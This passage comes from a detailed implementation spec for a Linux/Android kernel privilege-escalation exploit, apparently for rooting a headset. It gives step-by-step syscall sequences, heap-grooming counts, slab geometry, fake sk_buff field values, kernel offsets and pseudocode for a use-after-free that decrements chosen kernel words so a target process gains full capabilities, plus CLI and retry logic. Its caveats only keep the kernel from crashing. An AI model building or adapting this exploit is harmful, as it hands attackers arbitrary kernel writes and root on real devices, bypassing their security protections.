   `base = addr & ~0x7fff`; check all 12 slots `base + i*0xa00` exist among the
   leaked addresses. Prefer a candidate whose buddy block (`base ^ 0x8000`)
   also contains at least one leaked socket; otherwise use the first candidate.
   (The prototype's `find_full_slab()` also checks smaller orders but
   `run_attempt` rejects `order != 3`; a clean implementation can only look for
   order 3.)
4. Pick the first slot in that slab as `target`. In the prototype's scan this is
   always **slot 0** (the lowest-address object), so `parent_addr == base` and
   `np_off == 0x928` in practice. Compute `np = parent_addr + 0x928`,
   `np_off = np & 0xfff`; assert `parent_addr % 8 == 0` and `np_off` is one of
   the values produced by the formula for `i=0..11`. If there is no full
   order-3 slab, fail this run. The template still fills every candidate slot
   (the geometry helper is general and the same buffer is used for all
   candidates), but the capture/reclaim checks below assume the target is in
   the first 8 KiB chunk (`base`); keep that assumption if you keep slot-0
   selection.
5. (Optional, from the prototype) if a previous run recorded a missed block
   base, check whether addresses now fall in `[base, base+0x8000)`; log only.

Note: the 3000 objects are largely used for grooming. The selected target's 11
siblings are closed in §5.4; all other sockets are closed at cleanup. The
prototype does not close the 3000 before target selection.

### 5.3 Make the stale child on the target

```
connect(parent, ::ffff:127.0.0.1:l4port)         # ESTABLISHED over v4-mapped
setsockopt(parent, IPPROTO_IPV6, IPV6_ADDRFORM, AF_INET)
connect(parent, AF_UNSPEC)                        # EAFNOSUPPORT is acceptable
setsockopt(parent, SOL_SOCKET, SO_REUSEADDR, 1)
bind(parent, 127.0.0.1:0)
listen(parent, 8)
port = getsockname(parent)
client = socket(AF_INET, SOCK_STREAM|CLOEXEC); connect(client, 127.0.0.1:port)
child = accept4(parent, NULL, NULL, SOCK_CLOEXEC)
setsockopt(child, SOL_SOCKET, SO_LINGER, {1, 0})
close(client)
```

The parent fd stays open as the listener. The child is held open. Both are
created on the pinned CPU. Any failure before the parent is freed is safe: the
child's `pinet6` still points at live, cleaned-up parent memory, so closing the
child would run the destructor on zeros. Do not proceed to free the parent if
this phase failed.

The parent's IPv6 tail was nulled by `IPV6_ADDRFORM`'s cleanup; that is fine.
The child has the stale pointer only because it was cloned **after** the
conversion from an IPv4 listener; do not "fix" the parent by converting it
again.

### 5.4 Prepare the heap state

Order matters:

1. **Capture ring** (verified path): open the `kmalloc` perf tracepoint on self,
   filter `bytes_req == 8192`, `RESET` it; leave disabled until after the free.
   If it cannot be opened/validated, mark the verified path unavailable.
2. **Pipes**: create `512` pipes, set write-end capacity to 8 pages (32 KiB)
   with `fcntl(F_SETPIPE_SZ, 8*4096)` and keep those that report at least that
   (require ≥32). Create another `512` pipes with capacity 64 pages (256 KiB)
   (require ≥64). These are fd/memory pressure and page-allocator grooming
   aids. In the unverified fallback the prototype fills the small pipes with
   0x41 pages; in the verified path it does not fill either set.
3. **Template**: build the 32,400-byte buffer as in §4.6.
4. **AF_UNIX spray pairs**: close any previous pairs; create 512
   `socketpair(AF_UNIX, SOCK_DGRAM|SOCK_CLOEXEC, 0)` pairs; set `SO_RCVBUF` on
   end 0 and `SO_SNDBUF` on end 1 to 4 MiB (ignore failures). Keep all fds.
5. **Pressure sockets**: allocate 120 plain `AF_INET6` TCP sockets (no V6ONLY
   change needed) and keep them. They populate about 10 TCPv6 slabs and give
   the later "close every 12th" step full slabs to unfreeze.
6. **Pins**: scan the 3000 leaked addresses for **other** full order-3 slabs
   (all 12 objects present, base not `target_base` and not `target_base ^
   0x8000`). For up to 30 such slabs, close the socket of the first object in
   the slab and remember the slab base. These are the "pins": each close turns
   a full slab into a frozen partial slab on the per-CPU partial list.
   (In a non-perf/register-leak fallback, the prototype creates a second small
   batch of sockets instead; the 488 path uses the perf leak and reuses the
   3000, so that fallback is not needed.)
7. **Pre-spray**: for 4 waves, on pairs 0..255 send three datagrams per pair
   with sizes 7800, 16000, 32400 (use `MSG_DONTWAIT`; count successful sends).
   This is 4×256×3 = up to 3072 datagrams (~60 MB of data buffers). It is done
   **before** the parent slab is freed, so it cannot capture the target; it
   exists for allocator/fragmentation grooming and as pressure. No sleep
   between these sends in the prototype.
8. Close the (unused) probe/filler fds if any.

### 5.5 Free the parent slab and reclaim

1. Close the 11 sibling sockets of the target: every leaked socket index `j !=
   target` with `(addr[j] & ~0x7fff) == base`. Do not close the target itself
   yet.
2. Close the parent (`target`) socket; mark `armed=true`. From this instant the
   child must not be closed unless a capture is verified (or the unverified
   fallback is explicitly taken).
3. Close every 12th pressure socket (indices 0, 12, 24, …, 108), i.e. 10 of the
   120. Each closure of a socket in a full slab creates a new frozen partial
   slab and can trigger a per-CPU-partial drain. That drain moves the target
   slab (which is frozen with inuse=1, or already empty if the RCU callback ran
   first) onto the node partial list; the empty slab is then discarded to the
   buddy allocator, either during the drain or when the RCU callback frees the
   last object, provided the node's partial count is at least `min_partial`.
   See §2.6 for the RCU timing: the parent's actual free is RCU-deferred, and
   the 184 ms post-spray window spans that grace period.
4. **Verified capture path** (if the `kmalloc` tracepoint ID is known):
   - Enable the capture ring. For `round = 0..11`:
     - For each pair i in 256..511 send one 7800-byte datagram (`MSG_DONTWAIT`),
       then sleep 60 µs, regardless of send success. Count posted sends.
     - Collect all samples (up to 1024 per round); for each sample with
       `req == 8192 && alloc == 8192`: increment `size_hits`; if
       `ptr` is in `[base, base+0x8000)` increment `block_hits`; if
       `ptr == base`, set `captured=true` and stop.
   - After the rounds (or on capture), disable and close the capture ring.
   - If captured: log success. Else set a diagnostic `last_miss_base = base`,
     log size_hits/block_hits, and go to `out` **without closing the child**.
   - The check is on `ptr == base` because the template's np pointers are the
     absolute addresses `base+0x100`/`base+0x200`, and the selected target is
     slot 0, whose `pktoptions`/`rxpmtu` fields lie in the first 8 KiB chunk.
     The same 8 KiB object must therefore carry both the pointer fields and
     the fake blocks. `ptr` at `base+0x2000/0x4000/0x6000` only proves other
     chunks were claimed; it is not sufficient evidence that the first chunk
     is ours.
   - CPU is pinned throughout, so the allocations and the parent's frees use the
     same per-CPU slab state. Do not migrate during the capture window.
5. **Unverified fallback** (only if no `kmalloc` tracepoint ID could be
   validated): after step 3, skip perf and send 24 rounds of 16,000-byte
   datagrams on pairs 256..511 with 60 µs spacing. Then close the child
   unconditionally. This is less safe: a missed retry can close a stale child
   whose page was not reclaimed. The clean-room implementation may make this
   path explicit/diagnostic or omit it; the verified path is strongly
   preferred. If the prototype's 20/20 boots used the fallback, that fact is
   not recorded (see §10).
6. Close the remaining pressure sockets and any pin sockets not already closed
   (all pins are already closed in the perf-leak path).
7. **Trigger** (verified capture, or fallback): close the child; set a 1 ms
   delay (`usleep(1000)`), then optionally run the diagnostic readback.
8. Diagnostic readback (attempts < 100 in the prototype; skipped for capfix):
   receive every queued datagram from all pairs (nonblocking), compare each to
   the template. Expect the fake block's `fclone_ref` surrogate at
   +0xf0/+0x2f0 to have gone 2→1 (the only write the trigger makes to the
   template; `users` stays 1 because of the `skb_unref` fast path).
   This is a self-check of the trigger; it is not the correctness check for the
   cap (use `/proc`). `scan_unix` closes the pairs as it reads them. The
   prototype's io_uring ring arrays are dead code in the 488 fork; no ring
   spray happens.

### 5.6 Cleanup and failure handling

At `out`: disable/close the capture ring; close all AF_UNIX pairs; close all
pipes; close all 3000 sockets (only still-open ones); close pins/pressure; then:

- if the child is still open and the parent was already freed and capture was
  **not** verified: **do not close the child**. Fork a keeper: the child process
  calls `setsid()`, ignores `SIGHUP`, `SIGINT`, `SIGTERM`, `SIGQUIT`, redirects
  stdin/stdout/stderr to `/dev/null`, and loops on `pause()` forever. The
  parent closes its own child fd and continues. The keeper holds the last
  reference so `inet6_sock_destruct` never runs on uncontrolled memory.
  If `fork()` fails, the parent must not close the child; park itself (pause)
  and fail the run rather than risk a panic.
- if the parent was not freed (failed before arming), or the child was already
  triggered/closed: close the child normally.

A one-run function should return 0 only when the verified capture succeeded and
the child was closed (or when the unverified fallback ran to completion);
otherwise nonzero. On a miss, the run leaves one keeper process alive; repeated
retries can accumulate keepers, each holding one child fd. Bound total attempts
(§7) and stop on repeated misses.

### 5.7 Compact single-run pseudocode

```
run_attempt(t1, d1, t2, d2, slide, attempt_no):
    pin_cpu(2); raise RLIMIT_NOFILE/MEMLOCK
    fds, addrs = leak_tcpv6_sockets(3000)         # kmem_cache_alloc perf, req=2496
    base, target_slot = find_full_order3(addrs)   # 12 objects at base+i*0xa00
    if none: cleanup; return -1
    parent_fd = fds[target_slot]                  # target_slot == 0 in practice
    child = make_stale_child(parent_fd, v4port)   # ADDRFORM/listen/accept/linger
    if child < 0: cleanup; return -1
    if invalid_geometry(base, target_slot): cleanup; return -1
    template = build_template(base, t1, d1, t2, d2, slide)
    open kmalloc capture perf if discoverable     # filter bytes_req == 8192
    create 1024 pipes, 512 AF_UNIX pairs
    allocate 120 pressure sockets
    for up to 30 other full TCPv6 slabs: close one socket   # pins
    pre_spray(pairs[0..255], {7800,16000,32400} x 4 waves)
    close 11 siblings of parent_fd
    close parent_fd
    close pressure sockets 0,12,...,108
    if capture perf:
        captured = post_spray_verify(pairs[256..511], 7800, 12 rounds, 60us)
        if !captured: park_child(child); cleanup; return -1
    else:
        post_spray_unverified(pairs[256..511], 16000, 24 rounds, 60us)
    close(child)                                  # trigger the decrement(s)
    usleep(1000)
    cleanup; return 0
```

---

## 6. The capfix layer

### 6.1 CLI

```
capfix_clean --capfix <cred_hex> <target_pid> <slide_hex>
capfix_clean --decrement <target_hex> <delta> [<target2_hex> <delta2>] [--slide <slide_hex>]
capfix_clean --selftest
```

- `--capfix`: exactly as required. `<cred_hex>` is the 64-bit kernel address of
  the target `cred` (accept optional `0x`; must be a kernel pointer,
  8-byte-aligned, `>= 0xffffff8000000000`, `<= 0xfffffff000000000`).
  `<target_pid>` positive decimal. `<slide_hex>` 2 MiB aligned, `< 0x3000000000`;
  nonzero should be in `[0x1000000000, 0x3000000000)` (warn if outside).
- `--decrement`: one raw primitive run, no `/proc` verification. Two or four
  positionals. It needs the slide for the fake destructor; the brief's minimal
  form omitted it, so accept an optional `--slide <hex>` (and/or an environment
  variable) with default 0 for link-address/offline use. Validate target is a
  canonical kernel pointer, 4-byte aligned; for a second target require
  nonzero delta2, target2 != target, target2 4-byte aligned. Reject delta 0.
  Return 0 iff one run completed with a verified capture and the child was
  closed; nonzero otherwise. It performs no verification of the target value;
  the caller must use a safe target.
- `--selftest`: no device access, no syscalls that touch the kernel, no creds;
  exits 0 on all cases passing.
- Usage errors exit 2; a failed primitive run exits 1; target unreadable exits
  4; capfix final check fails exits 5. Keep logs on stdout, unbuffered, one line
  per significant step and each cap attempt; put a final one-line summary
  (`capfix: all five capability fields full ... writes=N` / `capfix: FAILED ...`).

### 6.2 Capfix algorithm

```
if (!read_proc_caps(pid)) fail(4)                   # before any kernel write
for each field i in [CapInh, CapPrm, CapEff, CapBnd, CapAmb]:
    tries = 0
    loop:
        cur = current 64-bit value from the latest status read
        if cur == FULL: break
        if tries >= 8: fail(5)
        d0 = (u32)cur - 0xffffffff
        d1 = (u32)(cur>>32) - 0x1ff
        choose (t0,w0,t1,w1):
            both nonzero -> (field_addr, d0, field_addr+4, d1)
            only d0      -> (field_addr, d0, 0, 0)
            only d1      -> (field_addr+4, d1, 0, 0)
            both zero    -> break (already full; handled above)
        tries++
        rc = run_attempt(t0,w0,t1,w1, attempt_no = 100 + field_index*9 + tries-1)
        if rc != 0: reread status (fail if unreadable); continue
        poll status up to 50 times, 5 ms apart (max 250 ms), until the target
            field == FULL; if unreadable -> fail(5)
        if not full: log and retry
    log field reached FULL
final reread; require all five == 0x000001ffffffffff
log summary and exit 0
```

- `tries` is incremented before the attempt and counts each call, including
  failed ones; cap at 8 per field. Total UAR runs are therefore bounded by 40
  (5 fields × 8).
- The `attempt` number is for logging and for selecting diagnostic readback
  (`attempt < 100`); capfix uses 100+. It does not affect the primitive.
- The per-field `delta` is recomputed from the current value before each
  retry, so partial or duplicate changes are handled. Typical success is 5
  writes (one per field), often both words in one run; if a field is already
  full, zero writes for that field.
- Before the first write, read `/proc/<pid>/status` and log all five fields plus
  the first `Uid` value. **Recommended extra guard (not in the prototype):**
  refuse `--capfix` if the target's real UID is not 0, or if `/proc/<pid>` does
  not exist. The intended target is the timer's already-uid-0 child; giving
  capabilities to an arbitrary process is dangerous. The prototype only logs
  the uid.
- Do not require `enforce == 0`. The helper runs before the timer's SELinux
  step; on the validated boots the helper worked with SELinux enforcing. Do not
  write `/sys/fs/selinux/enforce`, `selinux_state`, or any file.
- Do not modify `uid/euid` or any field other than the five capability qwords.
  The target is already uid 0.

### 6.3 `--decrement` semantics

One call = one run of the §5 lifecycle for `(target,delta)` or both words. It
does not poll `/proc`, does not know what object the target belongs to, and does
not retry by itself. It returns 0 if the reclaim was captured (verified) and
the child was closed, else nonzero. On a missed capture the child is parked, as
in §5.6. This mode exists for diagnostics and for the implementer's own
harmless-target tests; do not point it at arbitrary addresses. If the
implementation keeps the prototype's datagram readback, give `--decrement`
attempt number 0 (below 100) so the readback runs after the trigger; capfix uses
attempt numbers >=100 and skips it.

### 6.4 `--selftest` (offline)

Mock the cap reader/writer over an in-memory `cred` byte array; the mock write
must apply the same 32-bit wrapping decrement as the real primitive to the
target word(s). Cover at least:

1. all five fields `0xc0` → both words per field, 5 successful writes;
2. all five already full → zero writes;
3. mixed: one high-word-only field (passed in slot 0), one low-word-only field,
   one both-word field, one already full, one `0x00000001_00000000`-style field
   → 4 writes, no zero deltas, zero-word slots omitted correctly;
4. injected write failure then retry → correct number of calls, eventual
   success;
5. read failure before the first write → failure, zero writes;
6. read failure after a write (target gone) → failure;
7. a field that never changes (or is stuck) → fails after 8 attempts and the
   all-five final check fails;
8. argument validation: bad cred/pid/slide, `target2` without delta2, zero
   delta, target2 == target.

The selftest must not open perf, sockets, `/proc`, or any device; no `fork`/exec
needed. Prototype evidence: 5 cases pass in the supplied transcript.

---

## 7. What must be preserved, what can be simplified

### 7.1 Must preserve (load-bearing, validated)

- The **CVE-2026-143466** mechanism: connect(v4-mapped) → `IPV6_ADDRFORM` →
  `connect(AF_UNSPEC)` → bind/listen → accept child with linger → later close
  child. No cBPF, no TCP_DEFER_ACCEPT, no V/Q, no ooo tree.
- AF_INET6 parent objects from the TCPv6 cache; all 12 objects of the order-3
  slab owned by us and freed; target in the base 8 KiB chunk (`ptr == base`
  capture).
- Fake skb fields exactly: `sk=target-0xe8`, `destructor=cfi_jt+slide`,
  `fclone=SKB_FCLONE_CLONE`, `fclone_ref` surrogate = 2, `users=1`,
  `truesize=delta`, `head=0`, `_skb_refdst=0`, `_nfct=0`, ext=0.
- Template pointer offsets `0x100`/`0x200` and candidate field offsets
  `np+0x78`/`np+0x80`, periods 0x2000/0x4000/0x8000, 12 candidate slots.
- CPU pinning (CPU 2) and the same-CPU allocate/free/send/close flow.
- Order and approximate counts of the grooming: 3000 sockets, perf leak,
  full order-3 slab, 120 pressure sockets, up to 30 pins, close siblings then
  target then every-12th pressure, 4 pre-spray waves, 512 pairs, 12 rounds of
  8 KiB post-spray with 60 µs spacing, verified capture condition
  `req==8192 && alloc==8192 && ptr==base`.
- **Never close a stale child after its parent was freed unless capture was
  verified** (or the clearly-marked unverified fallback was deliberately
  chosen). Parking is mandatory on a miss.
- Per-cap-field `/proc` verification, delta recomputation, max 8 attempts,
  all-five final check, skip-zero words, two-word single run.

### 7.2 Can be dropped (not part of this primitive)

- KASLR callchain oracle, `set_slide_from_site`, `cred_alloc_ret`/oracle site
  tables, cred leak, helper child protocol, SELinux write, payload stages,
  Wi-Fi trust, ADB key/mount-namespace code, `--wifi-trust`, legacy
  `tiramisu` flow. These are in the fork but not used by `--capfix`.
- `io_uring` ring spray/scan arrays: dead code in the 488 fork (`g_ring_count`
  is never populated).
- The register/hardware-perf socket leak fallback (`REGS_*`, `select_full_order3_slabs`,
  `regs_measure`): only used when perf `kmem_cache_alloc` is unavailable. The
  488 path uses the 218 tracepoint; the fallback is not needed for a minimal
  helper.
- Diagnostic `scan_unix` readback for capfix (the prototype skips it for
  attempts ≥100). Keep it only in `--decrement`/debug if desired.
- The legacy scratch/`set_all_caps` path and the selftest's legacy cases.
- 0x41 filling of the pre-pipes in the verified path (prototype doesn't do it).

### 7.3 Possible simplifications to try only after the first working version

These are **not** validated; changing them can break the reclaim. Keep them
behind constants so they can be reverted:

- Reduce the pre-spray sizes/counts or the 1024 pipes; the 32400 payload is
  actually kmalloc-64k and cannot claim the target block, so its only role is
  pressure. Removing it may be possible but was not tested.
- Make the verified `kmalloc` capture mandatory and drop the unverified 16 KiB
  fallback (safer, but relies on tracepoint discovery).
- Reduce MAX_SOCKS (3000) or MAX_SOCKS/2; need enough full slabs and enough
  pins. 3000 worked 20/20. A smaller number may starve the order-3 selection.
- Drop the "buddy-owned" preference if it complicates selection; it is only a
  preference, not a correctness requirement.
- `fake_layout_ok` is a sanity check; a simpler implementation can validate
  the same overlap condition or omit it.

### 7.4 Recommended clean-room code structure

A single C file, statically linked for aarch64 with the project NDK, SPDX
`GPL-3.0-or-later`, no `#include` of engine/Bingsu/V4bel code, no copied code,
and only standard libc + Linux UAPI headers. Suggested sections/functions
(names are suggestions; write original code):

1. **Constants and struct helpers** — offsets above, `ld32/64`, `st32/64`.
2. **Logging** — single `logmsg()` with prefix `capfix:`; unbuffered stdout.
3. **Perf** — `perf_open_tracepoint(id)`, `perf_mmap(ring)`, `perf_filter`,
   `perf_enable`, `perf_collect()`, `perf_close()`; ID discovery/validation for
   `kmem_cache_alloc` (fixed 218 with fallback discovery) and `kmalloc`
   (discovery only).
4. **Socket-leak/slab** — `leak_tcpv6_addresses(3000)`, `find_full_order3()`.
5. **Stale child** — `make_stale_child()`.
6. **Template/fake skb** — `build_template()`, `put_fake_skb(template, off,
   target, delta, slide)`.
7. **Grooming/reclaim** — `create_pairs()`, `pre_spray()`, `post_spray_verify()`,
   `post_spray_unverified()`; constants grouped at the top.
8. **Trigger/cleanup** — `close_child()`, `park_child()`; one `run_attempt()`.
9. **capfix** — `read_status_caps(pid)`, `apply_capfix(ops, ...)` with mockable
   read/write callbacks, `selftest()`.
10. **main** — strict CLI parsing and exit codes.

The mockable `ops` boundary (read five caps / write one or two words) is
valuable: it lets `--selftest` exercise the real delta/retry logic with no
kernel access, exactly as the prototype did.

---

## 8. Pitfalls and safety limits

1. **Wrong CVE/mechanism.** Building the 143204 cBPF/TCP_DEFER_ACCEPT race
   will not produce this helper and has no supporting evidence. The working
   primitive is 143466. (See §0.)
2. **Closing a stale child after a missed capture can panic the kernel.**
   Once the parent's page is freed, `pinet6` points at whatever now owns that
   memory. If it is not our template, `pktoptions` can be a random pointer and
   `kfree_skb()` will dereference it. This is why misses park the child and why
   capture must be verified before `close(child)`. A parked keeper is holding a
   UAF socket; killing it, or process exit that closes it, reintroduces the
   risk. Keepers are leaked until reboot by design; do not kill them.
3. **Keeper fork failure.** If `fork()` fails, do not close the child. Stay
   alive (`pause`) or abort without closing; never let the child fd close.
4. **Wrong slide.** `sock_rmem_free.cfi_jt + slide` is called indirectly. A
   wrong/misaligned slide is an arbitrary indirect call; validate slide before
   arming and fail if the caller's value is implausible. Never derive a slide
   inside this helper by guessing; the timer's oracle provides it.
5. **Using the body address rather than the CFI stub.** `0xffffffc008eee964` is
   the function body; the callable address is `0xffffffc00943ff50` (the
   `sock_rmem_free.cfi_jt` entry). A CFI kernel will not accept the body.
6. **fclone flags.** `fclone` must be 2 (`SKB_FCLONE_CLONE`) and the
   `fclone_ref` surrogate must be 2. `fclone=0` frees the fake pointer via
   `skbuff_head_cache`; `fclone_ref=1` frees `fake-0xf0` via
   `skbuff_fclone_cache`. Both are kernel corruption/panic.
7. **`head`/`users`/`truesize`.** `head` must be 0 (skips shared-info free),
   `users` must be 1, `truesize` is the delta, `_skb_refdst`/`_nfct`/ext must be
   0. A zero delta is not harmless in principle (it still calls
   `sock_rmem_free`), so omit zero words rather than trying to "write zero".
8. **`perf_event_paranoid`.** Tracepoint `perf_event_open(pid=self)` is
   required. If the runtime context lacks permission, the helper must fail
   early with a clear message (not fall back to a wrong ID). The validated
   20/20 run was in the timer's uid-0 context; an unprivileged shell may not be
   able to open these events. Read `/proc/sys/kernel/perf_event_paranoid` in
   diagnostics; do not assume a value.
9. **SELinux.** The helper must not write `/sys/fs/selinux/enforce` or
   `selinux_state`. It reads `/proc/<pid>/status` of the timer's child (same
   `u:r:shell:s0` domain in the validated runs). If the target is not readable,
   exit 4 before doing any UAR work. SELinux should be enforcing during the
   helper; the timer drops enforcement afterward.
10. **FD limits.** Peak fd use is roughly 3000 sockets + 120 pressure + 1024
    AF_UNIX fds (512 pairs) + 1024 small-pipe fds + 1024 big-pipe fds +
    child/listeners/perf ≈ 6,200. Default Android RLIMIT_NOFILE may be
    1024/4096; `setrlimit` to 8192 is required (the prototype uses 8192).
    Failure to
    raise it will break the spray silently; check counts and abort with a clear
    error rather than limping on. Close only fds you own; use -1 sentinels;
    never double-close; check `socketpair`/`pipe` failures and adjust counts
    (the prototype requires ≥64 big pipes, ≥32 small pipes).
11. **Memory.** The pre-spray holds ~60 MB of datagram data plus post-spray
    (~24 MB), plus ~8 MB TCPv6 slab, pipe rings, perf buffers, and copies of
    the 32 KB template. Budget ~100 MB. The UNIX socket buffers are 4 MiB each;
    if the kernel clamps them, sends may fail with EAGAIN — count successes and
    still require capture. Do not treat a failed send as a captured allocation.
12. **CPU and timing.** SLUB per-CPU partial/frozen state is the core of the
    reclaim; all phases must run on the pinned CPU (CPU 2). The 60 µs spacing in
    the post-spray, the 1 ms post-trigger delay, and the 5 ms×50 status polling
    are deliberate. The target child's destructor runs synchronously in
    `close(child)` (the child is not `SOCK_RCU_FREE`), so no long wait is
    needed, but keep the bounded poll.
13. **Retries / attempt budget.** At most 8 UAR runs per cap field (40 total).
    Every miss can leak one parked keeper and one fd. Do not loop forever.
    Recompute deltas from `/proc` before each retry. If `/proc` becomes
    unreadable (target exited), stop immediately.
14. **Target identity.** `--capfix` should verify the real UID is 0 and the PID
    is alive before the first write; the cred pointer must be 8-byte aligned
    and a kernel address. The UAR write is to `cred+0x28..0x4c`; an offset or
    cred error writes into a live `cred`'s uid/securebits or adjacent memory.
    Never accept a target address from an untrusted source in `--decrement`.
15. **No SELinux/uid changes.** Do not run the legacy cap-scratch path, do not
    touch `cred+0x24` (securebits), and do not change UID/GID.
16. **`bytes_req == 8192` capture is per-process.** If the helper's own spray
    thread allocates other 8 KiB buffers (e.g. a large logging buffer, libc
    malloc via `stdio`, or a second thread's stack growth), spurious events may
    appear. The prototype allocates the 32,400-byte template *before* enabling
    the capture ring and uses a preallocated 32,400-byte post buffer. Do the
    same; only count events with `ptr == base` anyway. Use `malloc` before the
    capture window; avoid heap allocations inside the post-spray loop.
17. **Reading `/proc/<pid>/status`.** Parse the `CapInh:`, `CapPrm:`, `CapEff:`,
    `CapBnd:`, `CapAmb:` lines as 16-hex-digit 64-bit values; parse the first
    value of `Uid:` for the real UID. A 4 KB read is enough. Missing line or
    short read = unreadable. `/proc` output is the external oracle for capfix;
    use it after every write.
18. **Don't require SELinux permissive.** The timer's sequence is UAR helper,
    then SELinux step. The 20/20 boots had the helper succeed before any
    permissive write.
19. **Parked-keeper leak on repeated attempts.** With 40 max runs and 5 fields,
    worst case could leave 40 keepers. Consider failing after N consecutive
    misses or 2–3 attempts per field in production; the prototype's 8 is the
    upper bound validated. A miss is not a partial success to retry blindly:
    check `last_miss_base` / slab availability before repeating.
20. **Slab-order assumption.** The order-3/12-object geometry is derived and
    observed, not runtime-queried. If `find_full_slab` never finds an order-3
    full slab, fail cleanly; do not try to "fix" it by targeting order-2.
21. **`--decrement` with target2 but no slide.** The brief's minimal CLI lacks
    a slide; a real run needs one. Support `--slide` (or an env var) and
    document that no slide = link-time addresses only; never silently use a
    stale/guessed slide.
22. **Logging safety.** Never log raw kernel pointers as if they were verified;
    distinguish link-time vs live. Log `base`, target slot, np_off, capture
    status (size_hits/block_hits), per-field current/want/delta, and final
    result. The release-note log lines are useful evidence; keep the same
    semantic content.

---

## 9. Evidence and provenance

### 9.1 What was used for facts

- **Kernel source (GPL-2.0):** WSL `~/quest3/base-src`, Linux 5.10.246 tree.
  Verified: `net/ipv6/ipv6_sockglue.c` (`IPV6_ADDRFORM` branch, `inet6_cleanup_sock`
  call), `net/ipv6/af_inet6.c` (`inet6_sock_destruct`,
  `inet6_cleanup_sock`, `inet6_create` pinet6 init), `net/ipv6/tcp_ipv6.c`
  (`tcp_v6_syn_recv_sock` pinet6 init, `tcpv6_prot`), `net/ipv4/tcp_ipv4.c`
  (`tcp_v4_syn_recv_sock`, `tcp_prot.obj_size`), `net/core/sock.c`
  (`sk_clone_lock`/`sock_copy`, `sk_destruct`, `sk_rmem_alloc` macro,
  `proto_register` flags), `net/ipv4/inet_connection_sock.c`
  (`inet_csk_clone_lock`), `net/core/skbuff.c` (`sock_rmem_free`,
  `skb_release_head_state`, `skb_release_all`, `kfree_skbmem`,
  `__alloc_skb`, `kmalloc_reserve`), `include/net/sock.h` (sk_backlog union),
  `include/linux/ipv6.h` (`inet6_sk`, `tcp6_sock`), `include/trace/events/kmem.h`
  (tracepoint fields), `mm/slub.c` (`__slab_free`, `unfreeze_partials`,
  `put_cpu_partial`, `calculate_sizes`), `mm/slab_common.c`
  (`calculate_alignment`).
- **Stock kernel BTF** extracted from the 488 kernel image
  (`analysis/gate-work/488parts/boot.img.kernel`, 42,902,016 bytes, matching
  `boot_header_kernel_size` in `abi-52433670048800520/meta.json`); offsets in
  §4.2 verified there. `uar-impl` independently extracted BTF from
  `abi-.../boot_b.img` and reports the same `sk_buff=240`/fclone layout.
- **Stock kernel config** extracted from the same image (`extract-ikconfig`):
  `CONFIG_NR_CPUS=6`, `CONFIG_SLUB_CPU_PARTIAL=y`,
  `CONFIG_SLAB_FREELIST_HARDENED=y`, `CONFIG_SLUB_DEBUG` off, `CONFIG_HZ=300`,
  `CONFIG_PREEMPT=y`, `CONFIG_DEBUG_INFO_BTF=y`, `CONFIG_KASAN` off.
- **Kallsyms** `abi-.../kallsyms.txt` (runtime dump; slide `0x228aa00000`)
  cross-checked the link addresses in §4.1.
- **Public documentation only** (no source copied):
  `C:\Users\Admin\Downloads\V4bel-UAR\CVE-2026-143466\README.md` (root cause and
  lifecycle; it is the matching bug) and
  `CVE-2026-143204\README.md` (read only to establish that it is a *different*
  bug, not used by this helper). No V4bel C file, Bingsu `uar_exp.c`, or engine
  C file is to be read or copied by the implementer.
- **The unlicensed prototype's observable behaviour** (analysis only):
  `analysis/cleanroom-root/experimental/capfix_488.prototype.c` and its
  constants; the helper's 20/20 boot evidence and selftest transcript. The
  implementer must not read or copy these files. This spec describes their
  behaviour and the kernel facts behind it; no C source, comments, or
  expression is copied into the deliverable.
- **Evidence files**:
  - `analysis/cleanroom-root/caps-determinism-results.txt` — 20/20 fresh
    boots PASS, `uar_ok=True`, `all_five=True`, `rootd_eff/rootd_bnd =
    000001ffffffffff`, zero `caps scratch`, no `LEGACY`.
  - `analysis/cleanroom-root/experimental/Cleanroot-v0.8.3-cleanroot-alpha-RELEASE.md`
    — helper log excerpt: `capfix: CapBnd ... cur=0xc0/0 want=0xffffffff/0x1ff
    delta=0xc1/0xfffffe01`, `capfix: all five capability fields full
    ... writes=5`, `caps UAR: helper exit=0`; verification that all five fields
    were full in root and rootd.
  - `PCVRChat_on_quest/state/gate4/caps-fix-evidence/capfix_488-selftest.txt`
    — 5 mocked cases pass (both-words; already-full; mixed single/both;
    injected write failure + retry; read failure). Note the directory's
    `launch.log` is the **legacy rb-tree scratch run** (it shows `caps
    scratch`, not UAR); it is not evidence for this helper. No UAR runtime log
    was found in the workspace; the UAR runtime evidence is the release note
    plus the 20/20 boot summary.
  - `analysis/tiramisu-488-public/CLEANROOM-UAR.md` (branch `cleanroom-uar`;
    the file is on that branch, not `main`): clean-room rules and required CLI
    behavior. This spec follows and extends it.
  - `PCVRChat_on_quest/state/gate4/helpers/{capfix_488,timer_uar}` and
    `analysis/cleanroom-root/out/capfix_488` are the built prototype/helper
    (663,504 bytes); reverse-engineering them is not necessary and their code
    is not a source for the implementation.

### 9.2 Clean-room statement

The implementation must be an independent work written from this specification,
the GPL kernel source, the public vulnerability documentation, and the
project's own code. It must **not** copy or adapt C code from:

- `analysis/cleanroom-root/experimental/capfix_488.prototype.c`, any
  `engine/tiramisu.c`/`engine/capfix_488.c` or fork thereof;
- `Bingsu-Quest-3-Root`, `BingsuQuest3sRoot`, `Bingsu-488`, or any Bingsu
  harness/binary;
- `V4bel/UAR` sources, `xplicit-dev`, `AwesomeHyper`, `sofa7320`, `KeruxNeo`,
  `ChaYeWuu`/`XRING`, or Rootbeer/Lantern sources.

The public write-ups are documentation of the bug and of exploit ideas, not
licensed code to copy. Constants and offsets in this spec are facts derived from
kernel headers/BTF/source and verified against observed behavior; they are not
prototype expression. This specification is the project's own text and is
licensed **GPL-3.0-or-later**, consistent with the repository `LICENSE`; the new
helper must carry an SPDX header and the project copyright, with attribution to
the vulnerability reporters in `THIRD-PARTY-NOTICES.md` (documentation/credit
only, no code).

Status caveat: this is a specification, not a claim that a clean-room helper
has passed. The 20/20 evidence belongs to the unlicensed prototype; the new
implementation still needs its own selftest, a harmless-target primitive test,
and fresh-boot validation before shipping.

---

## 10. Open questions / uncertainties (do not silently assume)

1. **CVE number.** This spec says the primitive is CVE-2026-143466. The task
   brief said 143204. The code/README mapping and the prototype's flow
   (IPV6_ADDRFORM, no BPF/ooo) make 143466 the only matching bug. Update the
   brief/release notes; confirm with `lead` before publishing either number.
2. **Whether the 20/20 boots used the verified capture path or the unverified
   16 KiB fallback.** No UAR runtime log is available. The release note only
   shows capfix field lines. This matters for how much confidence to place in
   the `kmalloc` ID discovery; the verified path was implemented and is
   recommended, but "validated" evidence does not distinguish the two.
